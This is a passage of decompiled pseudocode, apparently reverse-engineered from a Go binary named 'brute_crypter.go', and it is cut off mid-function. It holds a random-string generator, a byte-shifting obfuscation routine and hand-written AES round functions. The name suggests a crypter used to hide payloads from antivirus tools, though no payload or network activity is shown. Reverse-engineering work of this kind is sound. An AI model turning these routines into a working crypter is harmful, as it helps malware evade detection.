  __int64 v9; // [rsp+60h] [rbp-80h]
  __int64 v10; // [rsp+68h] [rbp-78h]
  __int64 v11; // [rsp+70h] [rbp-70h]
  __int64 v12; // [rsp+78h] [rbp-68h]
  __int64 v13; // [rsp+80h] [rbp-60h]
  __int64 v14; // [rsp+88h] [rbp-58h]
  _QWORD v15[8]; // [rsp+90h] [rbp-50h] BYREF
  __int64 v16; // [rsp+D0h] [rbp-10h]
  __int64 v17; // [rsp+E8h] [rbp+8h]
  __int64 v18; // [rsp+E8h] [rbp+8h]
  _2__QWORDs v19; // 0:kr00_16.16

  while ( (unsigned __int64)v15 <= *(_QWORD *)(v1 + 16) )
  {
    v18 = a1;
    runtime.morestack_noctxt(a1);
    a1 = v18;
  }
  v17 = a1;
  v6[0] = 97;
  *(_QWORD *)&v6[1] = 0x6400000073LL;
  *(_QWORD *)&v6[3] = 0x7100000070LL;
  v7 = 0x650000006CLL;
  v8 = 0x6E0000006DLL;
  v9 = 0x7600000066LL;
  v10 = 0x7A00000069LL;
  v11 = 0x2000000075LL;
  v12 = 0x2C0000002ELL;
  v13 = 0x2F0000005CLL;
  v14 = 0x4000000021LL;
  v15[0] = 0x2400000023LL;
  v15[1] = 0x5E00000025LL;
  v15[2] = 0x2A00000026LL;
  v15[3] = 0x2900000028LL;
  v15[4] = 0x7D0000007BLL;
  v15[5] = 0x220000003ALL;
  v15[6] = 0x3F0000007CLL;
  v15[7] = 0x3C0000003ELL;
  v2 = runtime.makeslice(&RTYPE_int32, a1, a1);
  v16 = v2;
  for ( i = 0; v17 > i; i = v5 + 1 )
  {
    v5 = i;
    v19 = `math/rand.Intn`(37);
    if ( v19._0 >= 0x25u )
      runtime.panicIndex(v19._0, v19._1, 37);
    v2 = v16;
    *(_DWORD *)(v16 + 4 * v5) = v6[v19._0];
  }
  return runtime.slicerunetostring(0, v2, v17);
}


/* ---- main.ifsc  @ ./brute_crypter.go:219  ---- */
// main.ifsc
__int64 __golang main.ifsc(__int64 a1, __int64 a2, __int64 a3)
{
  __int64 v3; // r14
  __int64 result; // rax
  __int64 i; // rcx
  bool v6; // cc
  _UNKNOWN *retaddr; // [rsp+0h] [rbp+0h] BYREF
  __int64 v8; // [rsp+8h] [rbp+8h]
  __int64 v9; // [rsp+8h] [rbp+8h]
  __int64 v10; // [rsp+10h] [rbp+10h]
  __int64 v11; // [rsp+10h] [rbp+10h]
  __int64 v12; // [rsp+18h] [rbp+18h]

  while ( (unsigned __int64)&retaddr <= *(_QWORD *)(v3 + 16) )
  {
    v9 = a1;
    v11 = a2;
    v12 = a3;
    runtime.morestack_noctxt(a1);
    a1 = v9;
    a2 = v11;
    a3 = v12;
  }
  v10 = a2;
  v8 = a1;
  result = runtime.makeslice(&RTYPE_uint8, a2, a2);
  for ( i = 0; v10 > i; ++i )
  {
    v6 = i < 3;
    if ( i < 3 )
    {
      *(_BYTE *)(result + i) = *(_BYTE *)(v8 + i) - 1;
      v6 = i < 3;
    }
    if ( !v6 )
      *(_BYTE *)(result + i) = *(_BYTE *)(v8 + i) + 1;
    if ( i >= 6 )
      *(_BYTE *)(result + i) = *(_BYTE *)(v8 + i) - 2;
    if ( i >= 9 )
      *(_BYTE *)(result + i) = *(_BYTE *)(v8 + i) + 2;
    if ( i >= 12 )
      *(_BYTE *)(result + i) = *(_BYTE *)(v8 + i) - 3;
    if ( i >= 15 )
      *(_BYTE *)(result + i) = *(_BYTE *)(v8 + i) + 3;
    if ( i >= 18 )
      *(_BYTE *)(result + i) = *(_BYTE *)(v8 + i) - 4;
    if ( i >= 21 )
      *(_BYTE *)(result + i) = *(_BYTE *)(v8 + i) + 4;
    if ( i >= 24 )
      *(_BYTE *)(result + i) = *(_BYTE *)(v8 + i) - 5;
    if ( i >= 27 )
      *(_BYTE *)(result + i) = *(_BYTE *)(v8 + i) + 5;
    if ( i >= 30 )
      *(_BYTE *)(result + i) = *(_BYTE *)(v8 + i) - 6;
    if ( i >= 33 )
      *(_BYTE *)(result + i) = *(_BYTE *)(v8 + i) + 6;
  }
  return result;
}


/* ---- main.KeyExpansionCore  @ ./brute_crypter.go:263  ---- */
// main.KeyExpansionCore
__int64 __golang main.KeyExpansionCore(_BYTE *a1, unsigned __int64 a2, __int64 a3, unsigned __int64 a4)
{
  __int64 v4; // r14
  __int64 v5; // rbx
  unsigned __int64 v6; // rax
  unsigned __int64 v7; // rsi
  unsigned __int64 v8; // rdi
  unsigned __int64 v9; // rdx
  char v10; // r8
  __int64 result; // rax
  unsigned __int8 *v12; // [rsp+0h] [rbp-10h]
  _UNKNOWN *retaddr; // [rsp+10h] [rbp+0h] BYREF
  _BYTE *v14; // [rsp+18h] [rbp+8h]
  _BYTE *v15; // [rsp+18h] [rbp+8h]
  unsigned __int64 v16; // [rsp+20h] [rbp+10h]
  unsigned __int64 v17; // [rsp+20h] [rbp+10h]
  __int64 v18; // [rsp+28h] [rbp+18h]
  unsigned __int64 v19; // [rsp+30h] [rbp+20h]
  unsigned __int64 v20; // [rsp+30h] [rbp+20h]

  while ( (unsigned __int64)&retaddr <= *(_QWORD *)(v4 + 16) )
  {
    v15 = a1;
    v17 = a2;
    v18 = a3;
    v20 = a4;
    runtime.morestack_noctxt(a1);
    a1 = v15;
    a2 = v17;
    a3 = v18;
    a4 = v20;
  }
  v19 = a4;
  v14 = a1;
  v16 = a2;
  v12 = (unsigned __int8 *)runtime.mallocgc(a2, 0, 0);
  runtime.memmove(v12, v14, v16);
  if ( v16 <= 1 )
    runtime.panicIndex(1, v5, v16);
  v6 = v12[1];
  *v14 = v6;
  if ( v16 <= 2 )
    runtime.panicIndex(2, v14, 2);
  v7 = v12[2];
  v14[1] = v7;
  if ( v16 <= 3 )
    runtime.panicIndex(3, v14, 3);
  v8 = v12[3];
  v14[2] = v8;
  v9 = *v12;
  v14[3] = v9;
  if ( qword_B4FA18 <= v6 )
    runtime.panicIndex(v6, v14, qword_B4FA18);
  v10 = *((_BYTE *)off_B4FA10 + v6);
  *v14 = v10;
  if ( qword_B4FA18 <= v7 )
    runtime.panicIndex((unsigned int)v7, v14, qword_B4FA18);
  v14[1] = *((_BYTE *)off_B4FA10 + v7);
  if ( qword_B4FA18 <= v8 )
    runtime.panicIndex((unsigned int)v8, v14, qword_B4FA18);
  v14[2] = *((_BYTE *)off_B4FA10 + v8);
  if ( qword_B4FA18 <= v9 )
    runtime.panicIndex((unsigned int)v9, v14, qword_B4FA18);
  v14[3] = *((_BYTE *)off_B4FA10 + v9);
  if ( v19 >= qword_B4FA78 )
    runtime.panicIndex(v19, v14, qword_B4FA78);
  result = *((unsigned __int8 *)off_B4FA70 + v19);
  *v14 = result ^ v10;
  return result;
}


/* ---- main.KeyExpansion  @ ./brute_crypter.go:281  ---- */
// main.KeyExpansion
__int64 __golang main.KeyExpansion(
        __int64 a1,
        unsigned __int64 a2,
        __int64 a3,
        __int64 a4,
        unsigned __int64 a5,
        __int64 a6)
{
  __int64 v6; // r14
  __int64 i; // rcx
  __int64 result; // rax
  unsigned __int64 v9; // rcx
  __int64 j; // rdx
  __int64 k; // rdx
  int v12; // [rsp+0h] [rbp-1Ch] BYREF
  unsigned __int64 v13; // [rsp+4h] [rbp-18h]
  __int64 v14; // [rsp+Ch] [rbp-10h]
  _UNKNOWN *retaddr; // [rsp+1Ch] [rbp+0h] BYREF
  __int64 v16; // [rsp+24h] [rbp+8h]
  unsigned __int64 v17; // [rsp+2Ch] [rbp+10h]
  __int64 v18; // [rsp+34h] [rbp+18h]
  __int64 v19; // [rsp+3Ch] [rbp+20h]
  __int64 v20; // [rsp+3Ch] [rbp+20h]
  unsigned __int64 v21; // [rsp+44h] [rbp+28h]
  unsigned __int64 v22; // [rsp+44h] [rbp+28h]
  __int64 v23; // [rsp+4Ch] [rbp+30h]

  while ( (unsigned __int64)&retaddr <= *(_QWORD *)(v6 + 16) )
  {
    v16 = a1;
    v17 = a2;
    v18 = a3;
    v20 = a4;
    v22 = a5;
    v23 = a6;
    runtime.morestack_noctxt(a1);
    a1 = v16;
    a2 = v17;
    a3 = v18;
    a4 = v20;
    a5 = v22;
    a6 = v23;
  }
  for ( i = 0; i < 16; ++i )
  {
    if ( a2 <= i )
      runtime.panicIndex(i, a2, a2);
    if ( a5 <= i )
      runtime.panicIndex(i, a2, a5);
    *(_BYTE *)(a4 + i) = *(_BYTE *)(a1 + i);
  }
  v21 = a5;
  v19 = a4;
  v12 = 0;
  result = 16;
  v9 = 1;
  while ( result < 176 )
  {
    for ( j = 0; j < 4; ++j )
    {
      if ( a5 <= j + result - 4 )
        runtime.panicIndex(j + result - 4, a2, a5);
      *((_BYTE *)&v12 + j) = *(_BYTE *)(j + result + a4 - 4);
    }
    if ( (result & 0xF) == 0 )
    {
      v14 = result;
      v13 = v9;
      main.KeyExpansionCore(&v12, 4u, 4, v9);
      v9 = v13 + 1;
      result = v14;
      a5 = v21;
      a4 = v19;
    }
    for ( k = 0; k < 4; ++k )
    {
      if ( a5 <= result - 16 )
        runtime.panicIndex(result - 16, a2, a5);
      if ( a5 <= result )
        runtime.panicIndex(result, a2, a5);
      *(_BYTE *)(a4 + result) = *((_BYTE *)&v12 + k) ^ *(_BYTE *)(result + a4 - 16);
      ++result;
    }
  }
  return result;
}


/* ---- main.ShiftRowsLeft  @ ./brute_crypter.go:325  ---- */
// main.ShiftRowsLeft
_BYTE *__golang main.ShiftRowsLeft(_BYTE *result, unsigned __int64 a2)
{
  __int64 i; // rcx
  __int128 v3; // [rsp+10h] [rbp-10h]

  v3 = 0;
  if ( a2 == 0 )
    runtime.panicIndex(0, 0, 0);
  LOBYTE(v3) = *result;
  if ( a2 <= 5 )
    runtime.panicIndex(5, a2, a2);
  BYTE1(v3) = result[5];
  if ( a2 <= 0xA )
    runtime.panicIndex(10, a2, a2);
  BYTE2(v3) = result[10];
  if ( a2 <= 0xF )
    runtime.panicIndex(15, a2, a2);
  BYTE3(v3) = result[15];
  BYTE4(v3) = result[4];
  BYTE5(v3) = result[9];
  BYTE6(v3) = result[14];
  BYTE7(v3) = result[3];
  BYTE8(v3) = result[8];
  BYTE9(v3) = result[13];
  BYTE10(v3) = result[2];
  BYTE11(v3) = result[7];
  BYTE12(v3) = result[12];
  BYTE13(v3) = result[1];
  BYTE14(v3) = result[6];
  HIBYTE(v3) = result[11];
  for ( i = 0; i < 16; ++i )
  {
    if ( a2 <= i )
      runtime.panicIndex(i, a2, a2);
    result[i] = *((_BYTE *)&v3 + i);
  }
  return result;
}


/* ---- main.ShiftRowsRight  @ ./brute_crypter.go:352  ---- */
// main.ShiftRowsRight
_BYTE *__golang main.ShiftRowsRight(_BYTE *result, unsigned __int64 a2)
{
  __int64 i; // rcx
  __int128 v3; // [rsp+10h] [rbp-10h]

  v3 = 0;
  if ( a2 == 0 )
    runtime.panicIndex(0, 0, 0);
  LOBYTE(v3) = *result;
  if ( a2 <= 0xD )
    runtime.panicIndex(13, a2, a2);
  BYTE1(v3) = result[13];
  BYTE2(v3) = result[10];
  BYTE3(v3) = result[7];
  BYTE4(v3) = result[4];
  BYTE5(v3) = result[1];
  if ( a2 <= 0xE )
    runtime.panicIndex(14, a2, 14);
  BYTE6(v3) = result[14];
  BYTE7(v3) = result[11];
  BYTE8(v3) = result[8];
  BYTE9(v3) = result[5];
  BYTE10(v3) = result[2];
  if ( a2 <= 0xF )
    runtime.panicIndex(15, a2, 15);
  BYTE11(v3) = result[15];
  BYTE12(v3) = result[12];
  BYTE13(v3) = result[9];
  BYTE14(v3) = result[6];
  HIBYTE(v3) = result[3];
  for ( i = 0; i < 16; ++i )
  {
    if ( a2 <= i )
      runtime.panicIndex(i, a2, a2);
    result[i] = *((_BYTE *)&v3 + i);
  }
  return result;
}


/* ---- main.MixColumns  @ ./brute_crypter.go:379  ---- */
// main.MixColumns
unsigned __int8 *__golang main.MixColumns(unsigned __int8 *result, unsigned __int64 a2)
{
  unsigned __int64 v2; // rdx
  char v3; // dl
  unsigned __int64 v4; // rsi
  char v5; // si
  char v6; // si
  unsigned __int64 v7; // rdx
  unsigned __int64 v8; // rdi
  unsigned __int64 v9; // rdi
  char v10; // si
  unsigned __int64 v11; // rdi
  char v12; // si
  unsigned __int64 v13; // rdx
  unsigned __int64 v14; // rdi
  unsigned __int64 v15; // rdx
  char v16; // dl
  unsigned __int64 v17; // rsi
  char v18; // si
  char v19; // si
  unsigned __int64 v20; // rdx
  unsigned __int64 v21; // rdi
  unsigned __int64 v22; // rdi
  char v23; // si
  unsigned __int64 v24; // rdi
  char v25; // si
  unsigned __int64 v26; // rdx
  unsigned __int64 v27; // rdi
  unsigned __int64 v28; // rdx
  char v29; // dl
  unsigned __int64 v30; // rsi
  char v31; // si
  char v32; // si
  unsigned __int64 v33; // rdx
  unsigned __int64 v34; // rdi
  unsigned __int64 v35; // rdi
  char v36; // si
  unsigned __int64 v37; // rdi
  char v38; // si
  unsigned __int64 v39; // rdx
  unsigned __int64 v40; // rdi
  unsigned __int64 v41; // rdx
  char v42; // dl
  unsigned __int64 v43; // rsi
  char v44; // si
  char v45; // si
  unsigned __int64 v46; // rdx
  unsigned __int64 v47; // rdi
  unsigned __int64 v48; // rdi
  char v49; // si
  unsigned __int64 v50; // rdi
  char v51; // si
  unsigned __int64 v52; // rdx
  unsigned __int64 v53; // rdi
  __int64 i; // rcx
  __int128 v55; // [rsp+10h] [rbp-10h]

  v55 = 0;
  if ( a2 == 0 )
    runtime.panicIndex(0, 0, 0);
  v2 = *result;
  if ( qword_B4FA38 <= v2 )
    runtime.panicIndex(*result, a2, qword_B4FA38);
  v3 = *((_BYTE *)off_B4FA30 + v2);
  if ( a2 <= 1 )
    runtime.panicIndex(1, a2, 1);
  v4 = result[1];
  if ( qword_B4FA58 <= v4 )
    runtime.panicIndex(result[1], a2, qword_B4FA58);
  v5 = v3 ^ *((_BYTE *)off_B4FA50 + v4);
  if ( a2 <= 2 )
    runtime.panicIndex(2, a2, 2);
  v6 = result[2] ^ v5;
  if ( a2 <= 3 )
    runtime.panicIndex(3, a2, 3);
  LOBYTE(v55) = v6 ^ result[3];
  v7 = result[1];
  if ( qword_B4FA38 <= v7 )
    runtime.panicIndex(result[1], a2, qword_B4FA38);
  v8 = result[2];
  if ( qword_B4FA58 <= v8 )
    runtime.panicIndex(v8, a2, qword_B4FA58);
  BYTE1(v55) = result[3] ^ *((_BYTE *)off_B4FA30 + v7) ^ *result ^ *((_BYTE *)off_B4FA50 + v8);
  v9 = result[2];
  if ( qword_B4FA38 <= v9 )
    runtime.panicIndex(result[2], a2, qword_B4FA38);
  v10 = *((_BYTE *)off_B4FA30 + v9);
  v11 = result[3];
  v12 = result[1] ^ *result ^ v10;
  if ( qword_B4FA58 <= v11 )
    runtime.panicIndex(v11, a2, qword_B4FA58);
  BYTE2(v55) = v12 ^ *((_BYTE *)off_B4FA50 + v11);
  v13 = *result;
  if ( qword_B4FA58 <= v13 )
    runtime.panicIndex(*result, a2, qword_B4FA58);
  v14 = result[3];
  if ( qword_B4FA38 <= v14 )
    runtime.panicIndex(v14, a2, qword_B4FA38);
  BYTE3(v55) = result[2] ^ *((_BYTE *)off_B4FA50 + v13) ^ result[1] ^ *((_BYTE *)off_B4FA30 + v14);
  if ( a2 <= 4 )
    runtime.panicIndex(4, a2, 4);
  v15 = result[4];
  if ( qword_B4FA38 <= v15 )
    runtime.panicIndex(result[4], a2, qword_B4FA38);
  v16 = *((_BYTE *)off_B4FA30 + v15);
  if ( a2 <= 5 )
    runtime.panicIndex(5, a2, 5);
  v17 = result[5];
  if ( qword_B4FA58 <= v17 )
    runtime.panicIndex(result[5], a2, qword_B4FA58);
  v18 = v16 ^ *((_BYTE *)off_B4FA50 + v17);
  if ( a2 <= 6 )
    runtime.panicIndex(6, a2, 6);
  v19 = result[6] ^ v18;
  if ( a2 <= 7 )
    runtime.panicIndex(7, a2, 7);
  BYTE4(v55) = v19 ^ result[7];
  v20 = result[5];
  if ( qword_B4FA38 <= v20 )
    runtime.panicIndex(result[5], a2, qword_B4FA38);
  v21 = result[6];
  if ( qword_B4FA58 <= v21 )
    runtime.panicIndex(v21, a2, qword_B4FA58);
  BYTE5(v55) = result[7] ^ *((_BYTE *)off_B4FA30 + v20) ^ result[4] ^ *((_BYTE *)off_B4FA50 + v21);
  v22 = result[6];
  if ( qword_B4FA38 <= v22 )
    runtime.panicIndex(result[6], a2, qword_B4FA38);
  v23 = *((_BYTE *)off_B4FA30 + v22);
  v24 = result[7];
  v25 = result[5] ^ result[4] ^ v23;
  if ( qword_B4FA58 <= v24 )
    runtime.panicIndex(v24, a2, qword_B4FA58);
  BYTE6(v55) = v25 ^ *((_BYTE *)off_B4FA50 + v24);
  v26 = result[4];
  if ( qword_B4FA58 <= v26 )
    runtime.panicIndex(result[4], a2, qword_B4FA58);
  v27 = result[7];
  if ( qword_B4FA38 <= v27 )
    runtime.panicIndex(v27, a2, qword_B4FA38);
  BYTE7(v55) = result[6] ^ *((_BYTE *)off_B4FA50 + v26) ^ result[5] ^ *((_BYTE *)off_B4FA30 + v27);
  if ( a2 <= 8 )
    runtime.panicIndex(8, a2, 8);
  v28 = result[8];
  if ( qword_B4FA38 <= v28 )
    runtime.panicIndex(result[8], a2, qword_B4FA38);
  v29 = *((_BYTE *)off_B4FA30 + v28);
  if ( a2 <= 9 )
    runtime.panicIndex(9, a2, 9);
  v30 = result[9];
  if ( qword_B4FA58 <= v30 )
    runtime.panicIndex(result[9], a2, qword_B4FA58);
  v31 = v29 ^ *((_BYTE *)off_B4FA50 + v30);
  if ( a2 <= 0xA )
    runtime.panicIndex(10, a2, 10);
  v32 = result[10] ^ v31;
  if ( a2 <= 0xB )
    runtime.panicIndex(11, a2, 11);
  BYTE8(v55) = v32 ^ result[11];
  v33 = result[9];
  if ( qword_B4FA38 <= v33 )
    runtime.panicIndex(result[9], a2, qword_B4FA38);
  v34 = result[10];
  if ( qword_B4FA58 <= v34 )
    runtime.panicIndex(v34, a2, qword_B4FA58);
  BYTE9(v55) = result[11] ^ *((_BYTE *)off_B4FA30 + v33) ^ result[8] ^ *((_BYTE *)off_B4FA50 + v34);
  v35 = result[10];
  if ( qword_B4FA38 <= v35 )
    runtime.panicIndex(result[10], a2, qword_B4FA38);
  v36 = *((_BYTE *)off_B4FA30 + v35);
  v37 = result[11];
  v38 = result[9] ^ result[8] ^ v36;
  if ( qword_B4FA58 <= v37 )
    runtime.panicIndex(v37, a2, qword_B4FA58);
  BYTE10(v55) = v38 ^ *((_BYTE *)off_B4FA50 + v37);
  v39 = result[8];
  if ( qword_B4FA58 <= v39 )
    runtime.panicIndex(result[8], a2, qword_B4FA58);
  v40 = result[11];
  if ( qword_B4FA38 <= v40 )
    runtime.panicIndex(v40, a2, qword_B4FA38);
  BYTE11(v55) = result[10] ^ *((_BYTE *)off_B4FA50 + v39) ^ result[9] ^ *((_BYTE *)off_B4FA30 + v40);
  if ( a2 <= 0xC )
    runtime.panicIndex(12, a2, 12);
  v41 = result[12];
  if ( qword_B4FA38 <= v41 )
    runtime.panicIndex(result[12], a2, qword_B4FA38);
  v42 = *((_BYTE *)off_B4FA30 + v41);
  if ( a2 <= 0xD )
    runtime.panicIndex(13, a2, 13);
  v43 = result[13];
  if ( qword_B4FA58 <= v43 )
    runtime.panicIndex(result[13], a2, qword_B4FA58);
  v44 = v42 ^ *((_BYTE *)off_B4FA50 + v43);
  if ( a2 <= 0xE )
    runtime.panicIndex(14, a2, 14);
  v45 = result[14] ^ v44;
  if ( a2 <= 0xF )
    runtime.panicIndex(15, a2, 15);
  BYTE12(v55) = v45 ^ result[15];
  v46 = result[13];
  if ( qword_B4FA38 <= v46 )
    runtime.panicIndex(result[13], a2, qword_B4FA38);
  v47 = result[14];
  if ( qword_B4FA58 <= v47 )
    runtime.panicIndex(v47, a2, qword_B4FA58);
  BYTE13(v55) = result[15] ^ *((_BYTE *)off_B4FA30 + v46) ^ result[12] ^ *((_BYTE *)off_B4FA50 + v47);
  v48 = result[14];
  if ( qword_B4FA38 <= v48 )
    runtime.panicIndex(result[14], a2, qword_B4FA38);
  v49 = *((_BYTE *)off_B4FA30 + v48);
  v50 = result[15];
  v51 = result[13] ^ result[12] ^ v49;
  if ( qword_B4FA58 <= v50 )
    runtime.panicIndex(v50, a2, qword_B4FA58);
  BYTE14(v55) = v51 ^ *((_BYTE *)off_B4FA50 + v50);
  v52 = result[12];
  if ( qword_B4FA58 <= v52 )
    runtime.panicIndex(result[12], a2, qword_B4FA58);
  v53 = result[15];
  if ( qword_B4FA38 <= v53 )
    runtime.panicIndex(v53, a2, qword_B4FA38);
  HIBYTE(v55) = result[14] ^ *((_BYTE *)off_B4FA50 + v52) ^ result[13] ^ *((_BYTE *)off_B4FA30 + v53);
  for ( i = 0; i < 16; ++i )
  {
    if ( a2 <= i )
      runtime.panicIndex(i, a2, a2);
    result[i] = *((_BYTE *)&v55 + i);
  }
  return result;
}


/* ---- main.MixInverseColumns  @ ./brute_crypter.go:406  ---- */
// main.MixInverseColumns
unsigned __int8 *__golang main.MixInverseColumns(unsigned __int8 *result, unsigned __int64 a2)
{
  unsigned __int64 v2; // rdx
  char v3; // dl
  unsigned __int64 v4; // rsi
  char v5; // si
  unsigned __int64 v6; // rdx
  char v7; // dl
  unsigned __int64 v8; // rsi
  unsigned __int64 v9; // rdx
  unsigned __int64 v10; // rdi
  char v11; // dl
  char v12; // si
  unsigned __int64 v13; // rdi
  char v14; // si
  char v15; // dl
  unsigned __int64 v16; // rdi
  char v17; // dl
  unsigned __int64 v18; // rdx
  unsigned __int64 v19; // rdi
  char v20; // dl
  char v21; // si
  unsigned __int64 v22; // rdi
  char v23; // si
  char v24; // dl
  unsigned __int64 v25; // rdi
  char v26; // dl
  unsigned __int64 v27; // rdx
  unsigned __int64 v28; // rdi
  char v29; // dl
  char v30; // si
  unsigned __int64 v31; // rdi
  char v32; // si
  char v33; // dl
  unsigned __int64 v34; // rdi
  char v35; // dl
  unsigned __int64 v36; // rdx
  char v37; // dl
  unsigned __int64 v38; // rsi
  char v39; // si
  unsigned __int64 v40; // rdx
  char v41; // dl
  unsigned __int64 v42; // rsi
  unsigned __int64 v43; // rdx
  unsigned __int64 v44; // rdi
  char v45; // dl
  char v46; // si
  unsigned __int64 v47; // rdi
  char v48; // si
  char v49; // dl
  unsigned __int64 v50; // rdi
  char v51; // dl
  unsigned __int64 v52; // rdx
  unsigned __int64 v53; // rdi
  char v54; // dl
  char v55; // si
  unsigned __int64 v56; // rdi
  char v57; // si
  char v58; // dl
  unsigned __int64 v59; // rdi
  char v60; // dl
  unsigned __int64 v61; // rdx
  unsigned __int64 v62; // rdi
  char v63; // dl
  char v64; // si
  unsigned __int64 v65; // rdi
  char v66; // si
  char v67; // dl
  unsigned __int64 v68; // rdi
  char v69; // dl
  unsigned __int64 v70; // rdx
  char v71; // dl
  unsigned __int64 v72; // rsi
  char v73; // si
  unsigned __int64 v74; // rdx
  char v75; // dl
  unsigned __int64 v76; // rsi
  unsigned __int64 v77; // rdx
  unsigned __int64 v78; // rdi
  char v79; // dl
  char v80; // si
  unsigned __int64 v81; // rdi
  char v82; // si
  char v83; // dl
  unsigned __int64 v84; // rdi
  char v85; // dl
  unsigned __int64 v86; // rdx
  unsigned __int64 v87; // rdi
  char v88; // dl
  char v89; // si
  unsigned __int64 v90; // rdi
  char v91; // si
  char v92; // dl
  unsigned __int64 v93; // rdi
  char v94; // dl
  unsigned __int64 v95; // rdx
  unsigned __int64 v96; // rdi
  char v97; // dl
  char v98; // si
  unsigned __int64 v99; // rdi
  char v100; // si
  char v101; // dl
  unsigned __int64 v102; // rdi
  char v103; // dl
  unsigned __int64 v104; // rdx
  char v105; // dl
  unsigned __int64 v106; // rsi
  char v107; // si
  unsigned __int64 v108; // rdx
  char v109; // dl
  unsigned __int64 v110; // rsi
  unsigned __int64 v111; // rdx
  unsigned __int64 v112; // rdi
  char v113; // dl
  char v114; // si
  unsigned __int64 v115; // rdi
  char v116; // si
  char v117; // dl
  unsigned __int64 v118; // rdi
  char v119; // dl
  unsigned __int64 v120; // rdx
  unsigned __int64 v121; // rdi
  char v122; // dl
  char v123; // si
  unsigned __int64 v124; // rdi
  char v125; // si
  char v126; // dl
  unsigned __int64 v127; // rdi
  char v128; // dl
  unsigned __int64 v129; // rdx
  unsigned __int64 v130; // rdi
  char v131; // dl
  char v132; // si
  unsigned __int64 v133; // rdi
  char v134; // si
  char v135; // dl
  unsigned __int64 v136; // rdi
  char v137; // dl
  __int64 i; // rcx
  __int128 v139; // [rsp+10h] [rbp-10h]

  v139 = 0;
  if ( a2 == 0 )
    runtime.panicIndex(0, 0, 0);
  v2 = *result;
  if ( qword_B4FB18 <= v2 )
    runtime.panicIndex(*result, a2, qword_B4FB18);
  v3 = *((_BYTE *)off_B4FB10 + v2);
  if ( a2 <= 1 )
    runtime.panicIndex(1, a2, 1);
  v4 = result[1];
  if ( qword_B4FAD8 <= v4 )
    runtime.panicIndex(result[1], a2, qword_B4FAD8);
  v5 = v3 ^ *((_BYTE *)off_B4FAD0 + v4);
  if ( a2 <= 2 )
    runtime.panicIndex(2, a2, 2);
  v6 = result[2];
  if ( qword_B4FAF8 <= v6 )
    runtime.panicIndex(result[2], a2, qword_B4FAF8);
  v7 = v5 ^ *((_BYTE *)off_B4FAF0 + v6);
  if ( a2 <= 3 )
    runtime.panicIndex(3, a2, 3);
  v8 = result[3];
  if ( qword_B4FAB8 <= v8 )
    runtime.panicIndex(result[3], a2, qword_B4FAB8);
  LOBYTE(v139) = v7 ^ *((_BYTE *)off_B4FAB0 + v8);
  v9 = *result;
  if ( qword_B4FAB8 <= v9 )
    runtime.panicIndex(*result, a2, qword_B4FAB8);
  v10 = result[1];
  v11 = *((_BYTE *)off_B4FAB0 + v9);
  if ( qword_B4FB18 <= v10 )
    runtime.panicIndex(result[1], a2, qword_B4FB18);
  v12 = *((_BYTE *)off_B4FB10 + v10);
  v13 = result[2];
  v14 = v11 ^ v12;
  if ( qword_B4FAD8 <= v13 )
    runtime.panicIndex(v13, a2, qword_B4FAD8);
  v15 = *((_BYTE *)off_B4FAD0 + v13);
  v16 = result[3];
  v17 = v14 ^ v15;
  if ( qword_B4FAF8 <= v16 )
    runtime.panicIndex(result[3], a2, qword_B4FAF8);
  BYTE1(v139) = v17 ^ *((_BYTE *)off_B4FAF0 + v16);
  v18 = *result;
  if ( qword_B4FAF8 <= v18 )
    runtime.panicIndex(*result, a2, qword_B4FAF8);
  v19 = result[1];
  v20 = *((_BYTE *)off_B4FAF0 + v18);
  if ( qword_B4FAB8 <= v19 )
    runtime.panicIndex(result[1], a2, qword_B4FAB8);
  v21 = *((_BYTE *)off_B4FAB0 + v19);
  v22 = result[2];
  v23 = v20 ^ v21;
  if ( qword_B4FB18 <= v22 )
    runtime.panicIndex(v22, a2, qword_B4FB18);
  v24 = *((_BYTE *)off_B4FB10 + v22);
  v25 = result[3];
  v26 = v23 ^ v24;
  if ( qword_B4FAD8 <= v25 )
    runtime.panicIndex(result[3], a2, qword_B4FAD8);
  BYTE2(v139) = v26 ^ *((_BYTE *)off_B4FAD0 + v25);
  v27 = *result;
  if ( qword_B4FAD8 <= v27 )
    runtime.panicIndex(*result, a2, qword_B4FAD8);
  v28 = result[1];
  v29 = *((_BYTE *)off_B4FAD0 + v27);
  if ( qword_B4FAF8 <= v28 )
    runtime.panicIndex(result[1], a2, qword_B4FAF8);
  v30 = *((_BYTE *)off_B4FAF0 + v28);
  v31 = result[2];
  v32 = v29 ^ v30;
  if ( qword_B4FAB8 <= v31 )
    runtime.panicIndex(v31, a2, qword_B4FAB8);
  v33 = *((_BYTE *)off_B4FAB0 + v31);
  v34 = result[3];
  v35 = v32 ^ v33;
  if ( qword_B4FB18 <= v34 )
    runtime.panicIndex(result[3], a2, qword_B4FB18);
  BYTE3(v139) = v35 ^ *((_BYTE *)off_B4FB10 + v34);
  if ( a2 <= 4 )
    runtime.panicIndex(4, a2, 4);
  v36 = result[4];
  if ( qword_B4FB18 <= v36 )
    runtime.panicIndex(result[4], a2, qword_B4FB18);
  v37 = *((_BYTE *)off_B4FB10 + v36);
  if ( a2 <= 5 )
    runtime.panicIndex(5, a2, 5);
  v38 = result[5];
  if ( qword_B4FAD8 <= v38 )
    runtime.panicIndex(result[5], a2, qword_B4FAD8);
  v39 = v37 ^ *((_BYTE *)off_B4FAD0 + v38);
  if ( a2 <= 6 )
    runtime.panicIndex(6, a2, 6);
  v40 = result[6];
  if ( qword_B4FAF8 <= v40 )
    runtime.panicIndex(result[6], a2, qword_B4FAF8);
  v41 = v39 ^ *((_BYTE *)off_B4FAF0 + v40);
  if ( a2 <= 7 )
    runtime.panicIndex(7, a2, 7);
  v42 = result[7];
  if ( qword_B4FAB8 <= v42 )
    runtime.panicIndex(result[7], a2, qword_B4FAB8);
  BYTE4(v139) = v41 ^ *((_BYTE *)off_B4FAB0 + v42);
  v43 = result[4];
  if ( qword_B4FAB8 <= v43 )
    runtime.panicIndex(result[4], a2, qword_B4FAB8);
  v44 = result[5];
  v45 = *((_BYTE *)off_B4FAB0 + v43);
  if ( qword_B4FB18 <= v44 )
    runtime.panicIndex(result[5], a2, qword_B4FB18);
  v46 = *((_BYTE *)off_B4FB10 + v44);
  v47 = result[6];
  v48 = v45 ^ v46;
  if ( qword_B4FAD8 <= v47 )
    runtime.panicIndex(v47, a2, qword_B4FAD8);
  v49 = *((_BYTE *)off_B4FAD0 + v47);
  v50 = result[7];
  v51 = v48 ^ v49;
  if ( qword_B4FAF8 <= v50 )
    runtime.panicIndex(result[7], a2, qword_B4FAF8);
  BYTE5(v139) = v51 ^ *((_BYTE *)off_B4FAF0 + v50);
  v52 = result[4];
  if ( qword_B4FAF8 <= v52 )
